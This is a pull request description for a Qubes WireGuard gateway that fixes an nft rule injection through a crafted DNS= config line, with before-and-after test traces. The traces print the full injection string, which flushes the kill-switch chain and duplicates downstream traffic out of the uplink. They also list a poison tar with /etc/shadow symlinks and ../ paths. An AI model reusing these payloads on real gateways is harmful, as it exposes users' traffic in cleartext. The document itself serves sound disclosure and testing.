Fixes #1. A crafted `DNS =` line in a WireGuard `.conf` could add its own nft rules to the gateway. On a live gateway that was enough to copy downstream traffic out of the uplink in cleartext, while `qvpn status` still showed `killsw : loaded`.

What the PR changes:

- `mkvpn.sh` and `qvpn` validate every `.conf` field (IPv4 literals for `DNS` and `Address`, `DNS` must not equal `Endpoint`) before anything reaches the ruleset.
- `qvpn use` flushes conntrack, so open flows don't stay on the previous server.
- Config tars with symlink, hardlink or `../` entries are refused.
- `qinit.sh` loads the firewall before `eth0` comes up, and `qmode=nat` gets forward/input filtering.
- `build.sh` pins the SHA-256 of Tiny Core's `rootfs64.gz`.
- `qvif` handles XenStore states 7/8 and IPv6 `ip` values.

### Tested

Bare-metal Qubes OS 4.3.2 (Xen 4.19.6, KSM off). Stock `bbcbd6f` and this PR (`a4e4b88`) were built with `build.sh` from the same Tiny Core 17.x rootfs. Each was booted as a PVH gateway (kernel 6.18.66-2), with two real WireGuard servers in an upstream qube and Fedora 44 qubes downstream.

| Check | stock `bbcbd6f` | this PR |
|---|---|---|
| T1: crafted `DNS =` line, then 5 UDP packets from a downstream qube | loaded (and kept after `qvpn use srv1`); 10 cleartext copies on the uplink | `invalid IPv4 DNS`, 0 cleartext frames |
| T2: one DNS socket kept open across `qvpn use srv2` | `after_switch: FROM_VPN_DNS_1` (old server) | `after_switch: FROM_VPN_DNS_2` |
| T3: config with `DNS` = `Endpoint` | accepted, downstream DNS dead | refused, DNS keeps working |
| T4: config tar with symlinks, hardlink, `../` path | absolute symlink extracted, nothing outside `/run/vpn` | whole archive refused, gateway stays closed |
| T5: `qmode=nat`, one downstream qube pings another | 3/3 replies | 0/3 (NAT to the uplink still works) |
| Kill switch: `ifconfig wg0 down` | 0 replies | 0 replies |
| Normal use: DNS, HTTP, UDP through the tunnel | works | works |
| IPv6 frames from the gateway on the uplink | 0 | 0 |

The T1 lines that matter, stock (the injected `table ip cp` is loaded and duplicates traffic out of `eth0`):

```text
killsw : loaded
table inet qvpn
table ip cp
frames from the gateway MAC on the uplink during T1: 19; with SECRET payload in cleartext: 10
  #0053 vif355.0 src=00:16:3e:5e:6c:00 IPv4 UDP 10.137.0.62:38836 -> 10.99.9.9:9999 payload=b'SECRET-0-cleartext?'
```

and this PR:

```text
qvpn: /run/vpn/wg/inj.conf: invalid IPv4 DNS '10.99.1.1;};};flushchaininetqvpnoutput;...'
frames from the gateway MAC on the uplink during T1: 5; with SECRET payload in cleartext: 0
```

The tar check (T4) is hardening rather than a fix for a working attack. On stock, busybox tar already skips the `..` symlink and strips `../` from paths, so only the absolute symlink (`evil.conf -> /etc/shadow`) is extracted. One behaviour change to know about: with this PR a tar with any bad entry is refused as a whole, so the gateway stays closed instead of loading the good configs in it.

The PR's `mkvpn.sh` refuses the T1 and T3 configs, so the PR gateway got a hand-packed tar with the same files to test the gateway side. `make test` passes on both commits (48/48), and the PR's `build.sh` refuses a `rootfs64.gz` with one byte appended (stock builds it).

Not covered: a real VPN provider (servers and DNS are stand-ins in the upstream qube), the `qcwg-new.sh` dom0 flow, and `qvif` hotplug races. The last two ran only in `make test`.

Full record, scripts and raw logs: https://github.com/faycalbaklouti/qubes-os-security-lab/blob/eff29ae596a2b640e65f7aab327a6566e72d04de/proofs/James333666999__qubes-core-wg__2/README.md

<details><summary>T1-T3 traces, stock then this PR (verbatim excerpts)</summary>

Both runs: `xen-hypervisor-4.19.6-7.fc41`, `qubes-core-dom0-4.3.53-1.fc41`, gateway kernel `6.18.66-2.qubes.fc41`, KSM run = 0. Stock image SHA-256 `513395a9…862a`, PR image `9fa43f04…da05`.

```text
=== [stock] T1: crafted DNS= line (tabs + nft syntax: flush output chain, add a 'dup to 10.137.0.60 device eth0' table) ===
$ [gateway console] qvpn parse inj; qvpn use inj
address=10.99.0.2/32 dns=10.99.1.1;};};flush	chain	inet	qvpn	output;add	rule	inet	qvpn	output	accept;table	ip	cp{chain	cp{type	filter	hook	prerouting	priority	-300;iifname	"vif*"	dup	to	10.137.0.60	device	"eth0";};};table	inet	qvpn{chain	dns{ mtu=default endpoint=198.51.100.10 port=51820
qvpn: kill switch loaded for inj (endpoint 198.51.100.10:51820)
qvpn: tunnel up: inj (wg0 10.99.0.2 -> 198.51.100.10:51820), handshake ok
[exit 0]
$ [gateway console] qvpn status; nft list tables; nft list chain inet qvpn output | grep -c accept
config : inj   available: dnsep inj srv1 srv2 
tunnel : handshake 1s ago
xfer   : rx 92 tx 180 bytes
vifs   : vif356.0=10.137.0.62 
killsw : loaded
table inet qvpn
table ip cp
1
[exit 0]
$ [client] python3 probe.py secret   (UDP payload SECRET-n to 10.99.9.9:9999, should go only through wg0)
send SECRET-0 to 10.99.9.9:9999 -> UDP9999_OK
[... SECRET-1 to SECRET-4 the same ...]
frames from the gateway MAC on the uplink during T1: 19; with SECRET payload in cleartext: 10
  #0053 vif355.0 src=00:16:3e:5e:6c:00 IPv4 UDP 10.137.0.62:38836 -> 10.99.9.9:9999 payload=b'SECRET-0-cleartext?'
  #0054 vif355.0 src=00:16:3e:5e:6c:00 IPv4 UDP 10.137.0.62:38836 -> 10.99.9.9:9999 payload=b'SECRET-0-cleartext?'
  [... two copies each of SECRET-1 to SECRET-4 ...]
$ [gateway console] qvpn use srv1; nft list tables
qvpn: kill switch loaded for srv1 (endpoint 198.51.100.10:51820)
qvpn: tunnel up: srv1 (wg0 10.99.0.2 -> 198.51.100.10:51820), handshake ok
table ip cp
table inet qvpn
[exit 0]

=== [stock] T2: a long-lived DNS socket across 'qvpn use srv2' (srv1 DNS 10.99.1.1, srv2 DNS 10.99.2.1, same Address) ===
$ [client] python3 probe.py switch   (fixed source port 45353 -> 10.139.1.1:53)
before_switch: FROM_VPN_DNS_1
after_switch: FROM_VPN_DNS_1
upstream responder hits for the switch test:
20:35:57 dst=10.99.1.1:53 src=10.99.0.2:45353 b'pkt1-before-switch'
20:36:09 dst=10.99.1.1:53 src=10.99.0.2:45353 b'pkt2-after-switch'
$ [client] python3 probe.py dns   (new lookup after the switch)
new socket UDP 10.139.1.1:53 (raw) -> FROM_VPN_DNS_2

=== [stock] T3: config whose DNS equals its Endpoint (dnsep: DNS = Endpoint = 198.51.100.10) ===
$ [gateway console] qvpn parse dnsep; qvpn use dnsep
address=10.99.0.2/32 dns=198.51.100.10 mtu=default endpoint=198.51.100.10 port=51820
qvpn: kill switch loaded for dnsep (endpoint 198.51.100.10:51820)
qvpn: tunnel up: dnsep (wg0 10.99.0.2 -> 198.51.100.10:51820), handshake ok
[exit 0]
$ [client] python3 probe.py dns
getent ahostsv4 fresh-1797107781020499771.example -> no answer within 15 s
new socket UDP 10.139.1.1:53 (raw) -> no reply (TimeoutError)
```

```text
=== [pr2] T1: crafted DNS= line (tabs + nft syntax: flush output chain, add a 'dup to 10.137.0.60 device eth0' table) ===
$ [gateway console] qvpn parse inj; qvpn use inj
qvpn: /run/vpn/wg/inj.conf: invalid IPv4 DNS '10.99.1.1;};};flushchaininetqvpnoutput;addruleinetqvpnoutputaccept;tableipcp{chaincp{typefilterhookpreroutingpriority-300;iifname"vif*"dupto10.137.0.60device"eth0";};};tableinetqvpn{chaindns{'
[exit 1]
$ [gateway console] qvpn status; nft list tables; nft list chain inet qvpn output | grep -c accept
config : srv1   available: dnsep inj srv1 srv2 
tunnel : handshake 2s ago
xfer   : rx 556 tx 612 bytes
vifs   : vif362.0=10.137.0.62 
killsw : loaded
table inet qvpn
4
[exit 0]
$ [client] python3 probe.py secret   (UDP payload SECRET-n to 10.99.9.9:9999, should go only through wg0)
send SECRET-0 to 10.99.9.9:9999 -> UDP9999_OK
[... SECRET-1 to SECRET-4 the same ...]
frames from the gateway MAC on the uplink during T1: 5; with SECRET payload in cleartext: 0

=== [pr2] T2: a long-lived DNS socket across 'qvpn use srv2' (srv1 DNS 10.99.1.1, srv2 DNS 10.99.2.1, same Address) ===
$ [client] python3 probe.py switch   (fixed source port 45353 -> 10.139.1.1:53)
before_switch: FROM_VPN_DNS_1
after_switch: FROM_VPN_DNS_2
upstream responder hits for the switch test:
20:38:50 dst=10.99.1.1:53 src=10.99.0.2:45353 b'pkt1-before-switch'
20:39:02 dst=10.99.2.1:53 src=10.99.0.2:45353 b'pkt2-after-switch'

=== [pr2] T3: config whose DNS equals its Endpoint (dnsep: DNS = Endpoint = 198.51.100.10) ===
$ [gateway console] qvpn parse dnsep; qvpn use dnsep
qvpn: /run/vpn/wg/dnsep.conf: DNS (198.51.100.10) cannot equal Endpoint (198.51.100.10)
[exit 1]
$ [client] python3 probe.py dns
getent ahostsv4 fresh-1797107946969803047.example -> ['10.99.9.9']
new socket UDP 10.139.1.1:53 (raw) -> FROM_VPN_DNS_1
```

</details>

<details><summary>T4, T5, kill switch, normal use and uplink capture, stock then this PR (verbatim excerpts)</summary>

The test tar (same file for both runs):

```text
drwx------ root/root         0 2023-11-14 22:13 wg/
-rw------- root/root         5 2023-11-14 22:13 wg/default
-rw------- root/root       299 2023-11-14 22:13 wg/srv1.conf
lrwxrwxrwx root/root         0 2023-11-14 22:13 wg/evil.conf -> /etc/shadow
lrwxrwxrwx root/root         0 2023-11-14 22:13 wg/sbin -> ../../usr/local/sbin
-rwxr-xr-x root/root        21 2023-11-14 22:13 wg/sbin/pwned-via-symlink
lrwxrwxrwx root/root         0 2023-11-14 22:13 wg/rel -> default
hrw------- root/root         0 2023-11-14 22:13 wg/hl.conf link to etc/inittab
tar: Removing leading `../../' from member names
-rwxr-xr-x root/root        21 2023-11-14 22:13 ../../usr/local/sbin/pwned-via-dotdot
```

Stock (`ls` colour codes removed):

```text
=== [stock] T4: config archive with symlink / hardlink / ../ entries (poison.tar) ===
  [2026-12-12 20:35:33] qinit: uplink eth0 10.137.0.61 via 10.137.0.60
  [2026-12-12 20:35:33] qvpn: kill switch loaded (nothing forwarded until a tunnel is up)
  [2026-12-12 20:35:33] root@(none):~# qvpn: configs: evil srv1  - using 'srv1'
  [2026-12-12 20:35:33] qvpn: tunnel up: srv1 (wg0 10.99.0.2 -> 198.51.100.10:51820), handshake ok
$ [gateway console] ls -la /run/vpn/wg 2>&1; ls -la /usr/local/sbin | grep -c pwned; ls /usr/local/sbin | grep pwned; qvpn status
-rw-------    1 root     root             5 Nov 14  2023 default
lrwxrwxrwx    1 root     root            11 Dec 12 20:35 evil.conf -> /etc/shadow
lrwxrwxrwx    1 root     root             7 Dec 12 20:35 rel -> default
drwx------    2 root     root            60 Dec 12 20:35 sbin
-rw-------    1 root     root           299 Nov 14  2023 srv1.conf
0
config : srv1   available: evil srv1 

=== [stock] R: normal use through the tunnel (DNS, TCP, UDP) ===
getent ahostsv4 vpn-test.example -> ['10.99.9.9']
curl http://vpn-test.example:8080/ -> hello-through-the-tunnel
UDP 10.99.9.9:9999 -> UDP9999_OK
UDP 10.139.1.1:53 (raw) -> FROM_VPN_DNS_1

=== [stock] K: kill switch, wg0 down ===
UDP 10.99.9.9:9999 -> no reply (TimeoutError)
UDP 10.139.1.1:53 -> no reply (TimeoutError)
UDP 198.51.100.10:9999 -> no reply (TimeoutError)
ping 10.99.9.9 -> 2 packets transmitted, 0 received, 100% packet loss, time 1041ms
replies_with_wg0_down=0

=== [stock] uplink capture (every frame the gateway MAC 00:16:3e:5e:6c:00 sent, outside T1) ===
frames from gateway: 74; IPv6: 0; non-ARP non-WireGuard: 10 (of which SECRET copies from T1: 10)

=== [stock] T5: qmode=nat (documented test mode): can one downstream qube reach another? ===
  [2026-12-12 20:37:17] qinit: NAT-only mode (no VPN): masquerade out of eth0
killsw : MISSING
table ip qnat
$ [client] ping 10.137.0.63
ping 10.137.0.63 (other downstream qube) -> 3 packets transmitted, 3 received, 0% packet loss, time 2041ms
$ [client] curl http://10.99.9.9:8080/   (NAT out of eth0, expected to work in this mode)
hello-through-the-tunnel
```

This PR:

```text
=== [pr2] T4: config archive with symlink / hardlink / ../ entries (poison.tar) ===
  [2026-12-12 20:38:25] qvpn: kill switch loaded (nothing forwarded until a tunnel is up)
  [2026-12-12 20:38:25] qinit: uplink eth0 10.137.0.61 via 10.137.0.60
  [2026-12-12 20:38:25] root@(none):~# qvpn: refusing invalid or empty config archive on /dev/xvdb (32768 sectors)
  [2026-12-12 20:38:25] qvpn: no VPN configs found (import them with mkvpn.sh). Staying closed.
$ [gateway console] ls -la /run/vpn/wg 2>&1; ls -la /usr/local/sbin | grep -c pwned; ls /usr/local/sbin | grep pwned; qvpn status
ls: /run/vpn/wg: No such file or directory
0
config : none   available: 
tunnel : wg0 not created
killsw : loaded

=== [pr2] R: normal use through the tunnel (DNS, TCP, UDP) ===
getent ahostsv4 vpn-test.example -> ['10.99.9.9']
curl http://vpn-test.example:8080/ -> hello-through-the-tunnel
UDP 10.99.9.9:9999 -> UDP9999_OK
UDP 10.139.1.1:53 (raw) -> FROM_VPN_DNS_1

=== [pr2] K: kill switch, wg0 down ===
UDP 10.99.9.9:9999 -> no reply (TimeoutError)
UDP 10.139.1.1:53 -> no reply (TimeoutError)
UDP 198.51.100.10:9999 -> no reply (TimeoutError)
ping 10.99.9.9 -> 2 packets transmitted, 0 received, 100% packet loss, time 1031ms
replies_with_wg0_down=0

=== [pr2] uplink capture (every frame the gateway MAC 00:16:3e:5e:6c:00 sent, outside T1) ===
frames from gateway: 49; IPv6: 0; non-ARP non-WireGuard: 0 (of which SECRET copies from T1: 0)

=== [pr2] T5: qmode=nat (documented test mode): can one downstream qube reach another? ===
  [2026-12-12 20:39:46] qinit: NAT-only mode (no VPN): anti-spoofing + inter-qube isolation loaded
killsw : NAT-ONLY (NO VPN)
table inet qnat
$ [client] ping 10.137.0.63
ping 10.137.0.63 (other downstream qube) -> 3 packets transmitted, 0 received, 100% packet loss, time 2083ms
$ [client] curl http://10.99.9.9:8080/   (NAT out of eth0, expected to work in this mode)
hello-through-the-tunnel
```

</details>

<details><summary>Build, rootfs checksum and make test</summary>

Excerpt of `raw/build.log` (temporary paths shortened):

```text
== build OS: Ubuntu 24.04.5 LTS
4eff7d1c521a77f00da07c56dd80d2c9ca4d667bf0919bcb7f05f86bf663a6ae  rootfs64.gz
================ build stock at bbcbd6f54684937f37e69fe42f6bdd3d52eb4158 ================
build: done -> initramfs.gz (kernel 6.18.66-2.qubes.fc41.x86_64)
================ build pr2 at a4e4b8844a99f2004e78c970c51b2ab4bdad188d ================
build: verified ~/build/rootfs64.gz (sha256 4eff7d1c521a77f00da07c56dd80d2c9ca4d667bf0919bcb7f05f86bf663a6ae)
build: done -> initramfs.gz (kernel 6.18.66-2.qubes.fc41.x86_64)
== nft / wg bundled:
nftables v1.0.9 (Old Doc Yak #3)
wireguard-tools v1.0.20210914 - https://git.zx2c4.com/wireguard-tools/
same nft/wg binaries in both images
== image SHA-256
513395a9641e1feb18420c769a14cbbbd1cc7aef852d0f742ede1c84f612862a  initramfs-stock.gz
9fa43f04235e7c2d442eb48164f6bcd17439a16a6fc2fa131c3974e4edceda05  initramfs-pr2.gz

== rootfs64.gz with one byte appended, PR build.sh:
build: SHA-256 mismatch for /tmp/tampered.gz
  expected: 4eff7d1c521a77f00da07c56dd80d2c9ca4d667bf0919bcb7f05f86bf663a6ae
  actual  : 2599940753e9ffa557735957832369a59732e7272f123e2df0b54ac105ae8d48
  (set ROOTFS_SHA256=<sha256> only after verifying a newer Tiny Core rootfs64.gz release)
rc=1
== same file, stock build.sh:
gzip: /tmp/tampered.gz: unexpected end of file
build: done -> /tmp/tampered-out.gz (kernel 6.18.66-2.qubes.fc41.x86_64)
rc=0

== make test stock (bbcbd6f)
48 passed, 0 failed
ALL TESTS PASSED
== make test pr2 (a4e4b88)
48 passed, 0 failed
ALL TESTS PASSED
```

</details>

Written with AI assistance.
